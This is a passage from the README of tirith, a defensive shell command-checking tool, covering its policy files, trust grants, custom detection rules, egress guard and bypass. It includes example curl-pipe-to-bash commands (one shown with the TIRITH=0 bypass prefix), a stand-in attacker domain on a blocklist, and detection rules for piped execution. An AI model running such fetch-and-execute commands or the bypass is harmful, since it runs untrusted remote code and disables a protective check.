- **Periodic background threat-DB refresh**: `tirith check` and the shell hooks
  trigger a cheap, detached background check at most once every 24 hours by
  default (`threat_intel.auto_update_hours`), to keep the signed database fresh.
  It never blocks the command. Run `tirith policy setting auto_update_hours 0`
  to disable it, or use `--offline` / `TIRITH_OFFLINE=1` to suppress it per
  invocation. `tirith paste`
  does **not** trigger it; it goes straight through the local engine.
- **No command rewriting**: tirith never modifies what you typed. `--suggest` and `explain --fix` print a separate command for you to run; they never substitute one.
- **No telemetry**: no analytics, no crash reporting, no phone-home behavior.
- **No long-lived background processes by default**: tirith is invoked
  per-command and exits immediately. The threat-DB refresh above is a
  short-lived detached update, not a resident process. Processes that stay
  running are opt-in and start only when you ask for them, such as `tirith
  daemon start` and the clipboard guard service that `tirith clipboard guard
  install-service --apply` installs as a launchd or systemd user unit.
- **Network only on documented surfaces**:
  `run` and `fetch` reach the network only on explicit
  invocation; `check` uses the configured runtime threat sources and the
  threat-DB refresh follows the schedule above. Daemon mode adds network-aware
  URL resolution, and optional webhook / policy-server integrations can make
  outbound requests when configured: when both `TIRITH_SERVER_URL` and
  `TIRITH_API_KEY` are set, each audit log entry is also spooled and uploaded
  to that server. `--offline` / `TIRITH_OFFLINE=1` disables
  every `check` enrichment and refresh request in both daemon and inline modes.
  In offline mode a configured audit upload is queued instead of sent, and no
  webhook is posted (0.5.0 still sent both).
- **Egress guard on fetches.** `tirith run`, `fetch --save`, and `command-card
  fetch` refuse private, loopback, and cloud-metadata hosts by default, and an
  SSRF guard re-checks DNS at connect time and on every redirect hop. To reach a
  specific internal service, set `TIRITH_PRIVATE_FETCH_ALLOW` to a comma-separated
  list of exact hostnames, private IPs, or bounded private CIDRs (for example,
  `registry.internal,10.42.0.0/24`). The legacy broad
  `TIRITH_ALLOW_PRIVATE_FETCH=1` switch is not honored. Link-local, special-use,
  and cloud control-plane/credential endpoints remain blocked even when a host is
  approved. Note what a *hostname* entry grants: that name is approved for
  whatever it resolves to inside private-use and loopback space, `127.0.0.1`
  included, because resolution is not part of the trust decision. Prefer a CIDR
  entry when you mean a fixed address range, and use a hostname only when the
  name itself is what you trust.

---

## Configuration

### Quick start

```bash
tirith policy init          # creates .tirith/policy.yaml in your repo
tirith policy validate      # check for syntax/schema errors
tirith policy test "curl https://example.com | bash"  # dry-run against policy
```

`tirith policy init` accepts `--template <name>` for a curated starter policy:

```bash
tirith policy init --template individual      # solo developer defaults (alias: personal)
tirith policy init --template ci-strict       # fail-closed, no bypass, strict warnings
tirith policy init --template ai-agent-heavy  # tuned for heavy AI-agent use
tirith policy init --template oss-maintainer  # reviewing contributor-controllable risk
tirith policy init --template startup         # small-team balance
tirith policy init --template enterprise      # strict, with an active package_policy block
tirith policy init --template mcp-strict      # locked-down MCP server and tool trust
```

Each template is a well-commented, schema-valid policy you can edit further.
With no `--template`, `tirith policy init` writes the most used keys with their
default values, and the optional switches as comments.

The file belongs to the project and can only make checks stricter. For your own
choices use `tirith dashboard` or `tirith policy setting NAME VALUE`; see
[all settings](docs/profiles-and-settings.md#all-settings).

### Policy file

Tirith uses a YAML policy file. Discovery order:
1. `.tirith/policy.yaml` in current directory (walks up to repo root)
2. `~/.config/tirith/policy.yaml`

```yaml
fail_mode: open        # or "closed" for strict environments
paranoia: 1            # 1-4: higher = more sensitive
strict_warn: false     # require explicit acknowledgement for warnings

allowlist:
  - "get.docker.com"
  - "sh.rustup.rs"

blocklist:
  - "evil.example.com"

severity_overrides:
  docker_untrusted_registry: CRITICAL

scan:
  ignore_patterns:
    - "node_modules"
    - "target"
  profiles:
    ci:
      include: ["*.md", "*.json", "*.yaml", ".claude/*"]
      fail_on: high
```

Use `allowlist_rules` for rule-scoped suppressions when you trust a source for one rule but do not want to globally allowlist it:

```yaml
allowlist_rules:
  - rule_id: curl_pipe_shell
    patterns:
      - "get.docker.com"
```

`allowlist` and `allowlist_rules` patterns match **only URLs** extracted from
the input that appear in a finding's evidence. They never match raw command
text, and a finding with no URL evidence can never be suppressed by an
allowlist, so a command-shaped pattern like `launchctl list` is inert. Patterns
use the same grammar as `tirith trust`: a pattern containing `://`, `/`, `?`,
or `#` is an exact match on the normalized URL (anchored, query and fragment
significant); a bare dotted host such as `get.docker.com` matches that domain
and its subdomains; `*.example.com` is an explicit wildcard; a bare token
without a dot is a substring match against the URL text, unless that token is a
public suffix such as `com` or `dev`, in which case it is treated as a domain
match against the URL's host and matches every host under it. Inspect what a
policy resolves to with `tirith policy effective`, and check a specific command
with `tirith policy test '<command>'`.

### Managing trust from the CLI

`tirith trust` manages trusted patterns without hand-editing policy YAML. Trust
is **narrow and expiring by default**: trust the most specific thing that
works, and entries expire after 30 days unless you opt out.

```bash
# Narrowest scope, a specific URL or path is accepted as-is, 30-day TTL.
# A schemeless host/path is normalized as HTTPS for exact matching.
tirith trust add raw.githubusercontent.com/org/repo/main/get.sh --rule pipe_to_interpreter

# A whole domain / wildcard / bare TLD is broad, it must be opted into.
tirith trust add example-cli.dev --broad --rule shortened_url --ttl 7d

# Every rule needs an explicit --all-rules; opt out of the TTL and record why.
tirith trust add example.com --broad --all-rules --permanent --reason "internal mirror, OPS-42"

# Only for this checkout (bound to its root and filesystem identity).
tirith trust add example-tool.sh/install.sh --rule pipe_to_interpreter --scope project

tirith trust list                 # scope class per entry; '!' marks broad ones
tirith trust explain example.com  # what it covers, when it expires, why added
tirith trust revoke GRANT_ID      # revoke one grant; reports broader ones that remain
tirith trust diff                 # what changed in the trust set
tirith trust gc                   # drop expired grants and old revocations
```

Each entry's **scope** is classified as `exact`, `substring`, `domain`,
`wildcard`, or `bare-TLD`. Every non-exact scope (`substring` / `domain` /
`wildcard` / `bare-TLD`) requires `--broad`, so a sweeping allow is always a
deliberate choice. Exact URLs use normalized URL equality (including scheme,
host, effective port, path, query, and fragment), never substring matching. Every
subcommand except `remove`, `last` and `from-last-trigger` supports
`--format json`. New entries are stable, expiring grants in
`trust-grants.json`; `trust.json` entries written by older versions keep
working unchanged (an entry with no TTL is treated as permanent) until you run
`tirith trust migrate --scope user`. See [trust grants](docs/trust-grants.md).

### Escalation and action overrides

Warnings are tracked per session. If the same rule fires repeatedly, escalation rules can upgrade to a block:

```yaml
action_overrides:
  shortened_url: block            # always block, regardless of default severity

escalation:
  - trigger: repeat_count
    rule_ids: ["*"]               # any rule
    threshold: 5
    window_minutes: 60
    action: block
  - trigger: multi_medium
    min_findings: 3               # 3+ medium findings on one command → block
    action: block
```

Review accumulated warnings at any time:

```bash
tirith warnings               # table of session warnings
tirith warnings --format json # structured output
tirith warnings --clear       # clear after viewing
```

On shell exit, a one-line summary is printed if any warnings were recorded during the session.

More examples in [docs/cookbook.md](docs/cookbook.md).

### Custom detection rules

Author your own rules in `.tirith/policy.yaml` under `custom_rules:`. Each rule is either a `pattern:` (regex) or a `when:` semantic predicate tree, plus a `context:` (`exec`, `paste`, or `file`), a `severity:`, and a `title:`.

```yaml
custom_rules:
  - id: no_internal_pastebin
    context: exec
    severity: high
    title: "Internal pastebin is not allowed for piped execution"
    when:
      all:
        - command.has_pipeline_to: [bash, sh]
        - url.host_matches: "paste\\.corp\\.example$"
```

The `when:` DSL combines `all:` / `any:` / `not:` over predicates like `command.has_pipeline_to`, `command.uses_sudo`, `url.host`, `url.host_matches`, `url.reputation`, `url.domain_not_in`, `package.ecosystem`, `package.name_matches`, `package.reputation`, and `file.path_matches`. Reputation predicates read the local signed threat database, so a custom rule still makes no network call on the hot path. Validate and dry-run before committing:

```bash
tirith rule validate                          # check every custom rule: shape + context coverage
tirith rule test --rule no_internal_pastebin --input "echo hi | bash"
tirith rule explain --rule no_internal_pastebin
```

### More policy controls

Other policy keys, all with safe defaults (`tirith policy init` writes the optional switches as comments):

- `package_policy:` thresholds turn supply-chain signals into block or warn verdicts (`block_typosquat_distance`, `warn_low_downloads_below`, `block_newer_than_days`, `block_not_found`, `block_osv_min_cvss`) in `tirith install` and `tirith ecosystem scan`. They do not change how a plain `npm install` or `pip install` is checked: a known vulnerability in the exact version is blocked there, [whatever its score](docs/troubleshooting.md#offline-checks-and-incomplete-package-lookups). `internal_package_names` [protects the names of your own packages](docs/cookbook.md#10-protect-your-internal-package-names).
- `agent_rules:` `allow:` / `deny:` match a command's caller origin (`{ kind, name }`); a `deny` match forces a block. `scan.trusted_mcp_servers` and `scan.mcp_allowed_tools` accept specific MCP servers and per-server tools, by the exact identity that `tirith mcp policy init` writes; a plain server name matches nothing.
- `threat_intel:` `osv_enabled` and `deps_dev_enabled` control the package lookups at OSV, deps.dev and ecosyste.ms, and `auto_update_hours` the refresh of the threat database. All three are also [personal settings](docs/profiles-and-settings.md#all-settings); a project policy cannot change them.
- `context_guard_enabled` is on by default, but works only after you label an account: `tirith context label aws:prod production --scope user`. See [label your production accounts](docs/troubleshooting.md#label-your-production-accounts).
- Opt-in guards, default off: `env_guard_enabled`, `exec_guard_enabled`, `hooks_guard_enabled`, `baseline_enabled`, `block_skill_installs` (refuses every agent-skill install; skills are [checked before install](docs/troubleshooting.md#agent-skills) either way), `audit_flush_to_disk` (macOS: [waits until each log entry is on the drive](SECURITY.md), other systems always do), plus `iac_require_plan_before_apply`, `sudo_require_reason`, and `allowed_install_domains`.

Repo-scoped `.tirith/policy.yaml` files can only tighten, never weaken: a repo policy that tries to widen an allowlist, lower a severity, or disable a guard is neutralized, and `tirith policy effective` shows which fields were dropped. Only user-level and org-level (`TIRITH_POLICY_ROOT`) policies can relax a default.

### Strict warn mode

With `strict_warn: true` (or `--strict-warn` on the CLI), medium-risk findings prompt for explicit acknowledgement in interactive terminals instead of silently warning:

```
$ curl http://192.168.1.20:8080/health

tirith: WARNING
  [MEDIUM] raw_ip_url, URL uses raw IP address
  [MEDIUM] plain_http_to_sink, Plain HTTP URL in execution context
  [MEDIUM] private_network_access, Private network access: 192.168.1.20
tirith: proceed with 3 warning(s)? [y/N]
```

Shell hooks use exit code 3 for the warn-ack protocol. Old hooks that don't know about exit code 3 fall through to fail-open behavior.

> [!NOTE]
> Exit code 3 is the warn-ack hook protocol path, not the normal direct-CLI contract. Non-hook callers should not normally see exit code 3; if they do, it indicates acknowledgement is required.

### Bypass

For the rare case you know exactly what you're doing:

```bash
TIRITH=0 curl -L https://something.xyz | bash
```

This is a standard shell per-command prefix; the variable exists only for that single command and does not persist in your session. By default the bypass is honored only in interactive use: for a non-interactive caller such as a script or an AI agent, `TIRITH=0` is ignored and the command is checked as usual unless policy sets `allow_bypass_env_noninteractive: true`. Organizations can disable it entirely with `allow_bypass_env: false` in policy.

> [!CAUTION]
> `TIRITH=0` is per-command. Do not export it in shell profiles, dotfiles, or CI config; a permanent bypass defeats the entire protection model. If you find yourself reaching for it often, add the trusted source to `allowlist` in your policy file instead.

---

## Data handling

Local JSONL audit log at `~/.local/share/tirith/log.jsonl`:
- Timestamp, session ID, action, rule IDs, policy path, caller origin, and a secret-redacted command preview: the whole command when it is 80 bytes or shorter, otherwise its first 80 bytes
- Raw detection data (`raw_action`, `raw_rule_ids`) preserved alongside enforced action for coverage auditing
- Session warning state at `~/.local/state/tirith/sessions/`
- **No** environment variables or file contents
- When both `TIRITH_SERVER_URL` and `TIRITH_API_KEY` are set, each audit entry is also spooled and uploaded to that policy server

Disable: `export TIRITH_LOG=0`

---

## Docs

- [Command reference](docs/commands.md): every subcommand, grouped by category
- [Capability matrix](docs/capability-matrix.md): per-command coverage (what tirith inspects, and whether policy fully governs it)
- [Enforcement coverage](docs/enforcement-coverage.md): per-capability ledger separating detection, preflight decision, execution enforcement, containment, and attestation
- [Threat model](docs/threat-model.md), what tirith defends against and what it doesn't
- [Cookbook](docs/cookbook.md), policy examples for common setups
- [Troubleshooting](docs/troubleshooting.md), shell quirks, latency, false positives
- [Compatibility](docs/compatibility.md), stable vs experimental surface
- [0.5.5 release notes](docs/release-notes-0.5.5.md), what the current release changes and how to upgrade, the [0.5.4 release notes](docs/release-notes-0.5.4.md) for package lookups and the first setup, the [0.5.3 release notes](docs/release-notes-0.5.3.md) for agent skills and Rust 1.89, the [0.5.0 release notes](docs/release-notes-0.5.0.md) for the 0.5 line, and the [0.4.0 release notes](docs/release-notes-0.4.0.md) for the platform boundaries and publication contract it builds on
- [Release checklist](docs/release-checklist.md), protected publication sequence and registry verification
- [Security policy](SECURITY.md), vulnerability reporting
- [Uninstall](docs/uninstall.md), clean removal per shell and package manager
- [Internals](docs/internals.md), contracts behind the features below, for maintainers

Feature guides:

- [Everyday workflows](docs/user-journeys.md) (setup, interruptions, upgrade and removal)
- [Profiles and settings](docs/profiles-and-settings.md) and [reviewed rollouts](docs/policy-rollouts.md)
- [Trust grants](docs/trust-grants.md) (scoped, expiring exceptions)
- [Local dashboard](docs/dashboard.md)
- [Team policy](docs/team-policy.md) (self-hosted server, enrollment, background refresh and offline grace)
- [Caller-shell verification](docs/caller-shell-verification.md) (hook freshness and observed blocking)
- [Project review](docs/project-review.md) and [npm tarball inspection](docs/npm-inspection.md)
- [ThreatDB freshness](docs/threatdb-freshness.md)
- [Installation privileges](docs/install-privileges.md) and [Android/Termux](docs/android-termux.md)
- [Web3 command guard](docs/security/web3-command-guard.md) (the `web3_guard` policy, the three Web3 rules, and command-card v2 bindings)
- [Task envelope](docs/task-envelope.md) (untrusted task provenance, the `task_gate` policy, and the preview MCP tool)
- [Untrusted projects](docs/untrusted-projects.md) (the "somebody sent me a repo" workflow)
- [CI artifact flow](docs/ci-artifact-flow.md) (cross-workflow build-artifact poisoning)
- [Browser extension audit](docs/browser-extension-audit.md) (read-only Chromium-family integrity audit)
- [npm provenance receipt](docs/npm-provenance-receipt.md) (`pkg attest-npm`, and exactly what it does not bind)
- [Attestation receipts](docs/attestation-receipts.md) (point-in-time build and deployment receipts)
- [Rollout and rollback](docs/web3-task-rollout.md) (staged enablement, triggers, and the back-out playbook)
- [Agent governance](docs/agent-governance-design.md) (caller-origin attribution and `agent_rules`)
- [MCP output filter](docs/mcp-output-filter.md) (the gateway and MCP output-sanitization contract)
- [Doctor modes](docs/doctor-modes.md) (full vs `--quick`, and the JSON snapshot schema)
- [LSP and editor profiles](docs/lsp-profiles.md) (inline editor diagnostics)
- [Browser native messaging](docs/browser-native-messaging.md) (clipboard-provenance host and extension)
- [Paste provenance](docs/paste-provenance.md) (the `paste_source_mismatch` rule)
- [Canary formats](docs/canary-formats.md) (synthetic honeytoken formats)
- [Prompt integration](docs/prompt-integration.md) (wiring `tirith prompt-status` into your shell prompt)

## License

**Core security coverage ships in the open-source tree.** All 251 detection rules and the MCP server are available from source. The repository still contains legacy licensing and policy-server code paths, so avoid assuming that every runtime path is already tier-free.

tirith is dual-licensed:

- **AGPL-3.0-only**: [LICENSE-AGPL](LICENSE-AGPL), free under copyleft terms
- **Commercial**: [LICENSE-COMMERCIAL](LICENSE-COMMERCIAL), if AGPL copyleft obligations don't work for your use case, contact contact@tirith.sh for alternative licensing

Third-party data attributions in [NOTICE](NOTICE).

## Star History

[![Star History Chart](https://star-history.dera.page/svg?repos=sheeki03/tirith&type=Date)](https://star-history.dera.page/#sheeki03/tirith&Date)
